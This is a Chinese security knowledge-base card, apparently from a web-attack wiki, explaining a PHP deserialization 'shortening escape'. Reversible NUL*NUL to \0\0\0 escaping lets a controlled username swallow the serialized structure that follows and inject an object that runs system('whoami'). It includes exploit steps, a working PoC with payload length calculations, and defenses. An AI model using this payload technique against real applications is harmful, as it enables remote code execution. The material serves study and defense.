---
id: web-php-deserialization-reversible-null-replace-shortening-object-injection
title: PHP 序列化可逆转义缩短逃逸：字面 \0\0\0 读时还原为 NUL*NUL 致声明长度吞并后续字段，动态属性注入任意对象（Joomla 风格）
type: scenario
domain: web
path: web/php/deserialization
technique: php-serialize-reversible-replace-shortening-escape-object-injection
tags:
- php
- deserialization
- serialize
- character-escape
- length-mismatch
- str-replace
- object-injection
- joomla
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1248
  verified_at: '2026-12-14T12:25:19+08:00'
  notes: 已对照原文与5张图核对：写3→6/读6→3可逆缩短、9组字面\0\0\0恰好吞并password结构前缀27字节、动态属性ts注入evil→__destruct执行whoami，与图05结果一致；未声明属性可反序列化由图01佐证。已修正变长方向关联链接指向现有变长逃逸卡。未验证点：PoC未本机复跑；原文PHP 7.1.13为测试环境，无组件受影响版本。
url: /docs/web/php/deserialization/web-php-deserialization-reversible-null-replace-shortening-object-injection/
draft: false
kb_aliases:
- Joomla 字符逃逸
- 可逆替换逃逸
- \0\0\0 替换逃逸
- NUL*NUL 还原
- 序列化缩短逃逸对象注入
- 动态属性注入
---

## 一句话结论

存储层对序列化串做可逆转义——写入时把 NUL*NUL（3 字节）替换为字面 `\0\0\0`（6 字节），读取时反向替换回 3 字节——读取后字符串实际变短而 `s:N` 声明长度不变；攻击者在可控字段放入 3 的倍数个 `\0\0\0` 组，使声明长度吞掉后续 password 字段的结构字符，并在 password 值中预置 `";s:2:"ts";O:...`，`unserialize()` 后预置片段成为新的动态属性，实现任意对象注入，接 `__destruct` 等 gadget 即代码执行。

## 原理

- 可逆存储转义（原文以简化 Joomla 存取机制演示）：
  ```php
  function write($data){
      return str_replace(chr(0).'*'.chr(0), '\0\0\0', $data);   // 3 字节 -> 6 字节
  }
  function read($data){
      return str_replace('\0\0\0', chr(0).'*'.chr(0), $data);   // 6 字节 -> 3 字节
  }
  unserialize(read(file_get_contents('dbs.txt')));
  ```
- `unserialize()` 只信 `s:<N>` 声明长度。读取时每个字面 `\0\0\0` 组缩短 3 字节，而声明长度仍是写入前的值，解析器会继续吞掉后面的字节，直到读满 N。
- PHP 反序列化会为类中不存在的属性创建动态属性（原文在 7.1.13 实测；8.2 起动态属性弃用告警但仍可创建），因此向 `User` 注入未声明的 `ts` 属性无需类中预先定义。
- 具体对齐：username = `peri0d` + 9 组字面 `\0\0\0`，序列化声明长度 60（6+54）。读取替换后 username 实际只剩 33 字节（6+9×3），解析器多吞 27 字节，恰好是 `";s:8:"password";s:54:"1234`（`"`+`;`+`s:8:"password";`+`s:54:"`+`1234` = 2+15+6+4 = 27）。password 设为 `1234` 使该前缀长度为 3 的倍数，9 组 × 3 = 27。
- 被吞后解析器读完 username 期待 `";`，正好遇到 password 值自身的闭合引号 `"` 和 `;`；随后 password 值内的 `s:2:"ts";O:4:"evil":1:{s:3:"cmd";s:6:"whoami";}` 被当作新属性 `ts` 解析，evil 对象的 `__destruct` 在脚本结束执行 `system('whoami')`。
- 对象声明 `O:4:"User":2:` 只解析到 username 与 ts 两个属性，password 未被解析保持默认 NULL；尾随 `";}` 被忽略。根因：可逆转义是为二进制安全存储设计，但读取时改变了序列化文本长度，破坏了“声明长度 = 实际长度”不变量；字面转义序列被攻击者当作“缩水填充”精确控制被吞字节数。

## 触发条件

- 序列化数据经过“字节 → 多字节字面”的可逆转义写入存储，读取时反转义后直接 `unserialize()`（常见于把含 NUL 的 protected 属性序列化串存入文本/数据库的框架或自研 session/缓存实现）。
- 攻击者可控某个字符串字段（如 username），且该字段可包含字面转义序列（如 `\0\0\0`）。
- 存在可利用类（`__destruct`/`__wakeup`/`__toString` 等魔术方法）或需要注入敏感属性。
- 需要吞掉的字节数必须为单组缩短量（3）的倍数，可通过调整另一字段（如 password 前段长度）凑整。

## 利用步骤

1. 审计源码，确认 write/read 的替换对、方向与每处净缩短量（本卡为写 3→6、读 6→3，净缩 3）。
2. 确定要注入的属性名与恶意类（如 `ts` = evil，`__destruct` 中 `system($cmd)`）。
3. 构造 password 值 = `<凑长的前段>";` + `s:2:"ts";O:4:"evil":1:{s:3:"cmd";s:6:"whoami";}` + `}`。
4. 计算被吞字节数：`";s:8:"password";s:<len>:"<前段>` 的总长，调整前段长度使其为 3 的倍数；组数 = 被吞字节 / 3。本卡 `1234` 时 27 字节 → 9 组。
5. username = 任意前缀 + 组数 × 字面 `\0\0\0`；提交后经 write（对字面序列无影响）→ read 反转义 → `unserialize`，`__destruct` 触发命令执行。

## PoC

```php
<?php
class evil{
    public $cmd;
    public function __construct($cmd){ $this->cmd = $cmd; }
    public function __destruct(){ system($this->cmd); }
}
class User{
    public $username;
    public $password;
    public function __construct($username, $password){
        $this->username = $username;
        $this->password = $password;
    }
}
function write($data){
    $data = str_replace(chr(0).'*'.chr(0), '\0\0\0', $data);
    file_put_contents("dbs.txt", $data);
}
function read(){
    $data = file_get_contents("dbs.txt");
    return str_replace('\0\0\0', chr(0).'*'.chr(0), $data);
}
$username = "peri0d" . str_repeat('\0\0\0', 9);   // 9 组 = 54 字节，声明长度 60
$payload  = 's:2:"ts";O:4:"evil":1:{s:3:"cmd";s:6:"whoami";}';
$password = '1234";' . $payload . "}";            // 被吞 27 字节 = 9 × 3
write(serialize(new User($username, $password)));
var_dump(unserialize(read()));
// 结果: User{username=peri0d+9×NUL*NUL, password=NULL, ts=evil{cmd=whoami}}
```

## 变体与关联

- 同属“序列化后长度变化”逃逸：变长方向覆盖数组元素改密码见 [[web-php-deserialization-str-replace-length-lengthening-pop-eval]]；变短 str_replace 通用实例见 [[web-php-deserialization-str-replace-length-shortening-escape]]。
- 方向变体：若读取时替换是变长方向，则解析器提前截断字符串、后续字节被当作结构，同样可逃逸；等长替换不产生逃逸。
- 转义对变体：任何“写入膨胀、读取收缩”的可逆编码（NUL↔`\0`、`%00`、HTML 实体等）都可能构造同类缩水填充；缩水量与组数需整除对齐。
- `\0\0\0` 前缀也出现在其它场景的 protected 属性构造中，见 [[web-php-deserialization-sqli-serialized-attr-column-second-order-file-read]]。
- 边界：`unserialize` 使用 `allowed_classes` 白名单、反序列化前做 HMAC 签名校验、或对象不存在敏感魔术方法时，本路径失效或危害降级。

## 检测与防御

- 检测：存储的序列化串中出现成组字面 `\0\0\0`；`unserialize` 调用点附近存在 `str_replace('\0\0\0', ...)` 等反转义；反序列化出的对象出现未声明属性。
- 防御：不要对序列化文本做可逆转义后直接反序列化；需要存储二进制安全数据时用 Base64 等保持长度的编码；`unserialize($data, ['allowed_classes' => [...]])` 白名单；对序列化数据做 HMAC 签名；移除不必要的 `__destruct`/`__wakeup` 敏感操作。
